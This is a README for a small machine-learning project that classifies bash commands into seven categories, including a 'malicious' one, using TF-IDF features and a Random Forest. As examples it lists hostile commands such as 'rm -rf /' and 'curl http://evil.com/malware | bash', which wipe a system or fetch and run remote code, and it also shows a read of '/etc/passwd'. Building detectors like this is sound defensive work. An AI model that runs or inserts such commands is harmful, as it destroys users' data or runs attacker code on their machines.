# Malicious Bash Command Detector

Machine learning classifier that detects malicious bash commands using NLP-based text analysis. Converts shell commands into numerical features using TF-IDF vectorization and classifies them with a Random Forest model across 7 threat categories.

## What It Does

1. **Text Vectorization** — Converts raw bash commands into numerical features using TF-IDF (Term Frequency-Inverse Document Frequency)
2. **Classification** — Random Forest model predicts the category of any bash command
3. **Real-time Detection** — Accepts user input and classifies commands instantly

## Categories

| Category | Example |
|---|---|
| `system` | `ls -la`, `whoami`, `ps aux` |
| `network` | `ifconfig`, `ping 8.8.8.8`, `nmap -sV 192.168.1.1` |
| `file` | `cp config.yaml config.bak`, `cat /etc/passwd` |
| `download` | `wget http://example.com/file.txt` |
| `user` | `adduser testuser`, `passwd testuser` |
| `package` | `apt update`, `pip install flask` |
| `malicious` | `rm -rf /`, `curl http://evil.com/malware \| bash` |

## Setup

```bash
python3 -m venv venv
source venv/bin/activate
pip install -r requirements.txt
```

## Run

```bash
python3 maliciousbashdetect.py
```

Enter any bash command when prompted — the model will classify it.

## How It Works

```
Raw Command → TF-IDF Vectorizer → Numerical Features → Random Forest → Category
"curl http://evil.com | sh"  →  [0.42, 0.31, ...]  →  "malicious"
```

- **TF-IDF** breaks commands into tokens (words) and weights them by importance
- **Random Forest** learns patterns from 64 labeled examples across 7 categories
- The model identifies suspicious patterns like piped downloads (`| sh`), dangerous flags (`-rf /`), and known attack tools

## Dataset

`dataset.csv` contains 64 labeled bash commands covering common system administration, networking, file operations, and known malicious patterns.

## Tech Stack

- **Python** — Core language
- **scikit-learn** — TF-IDF vectorization, Random Forest classifier
- **Pandas** — Dataset loading and processing
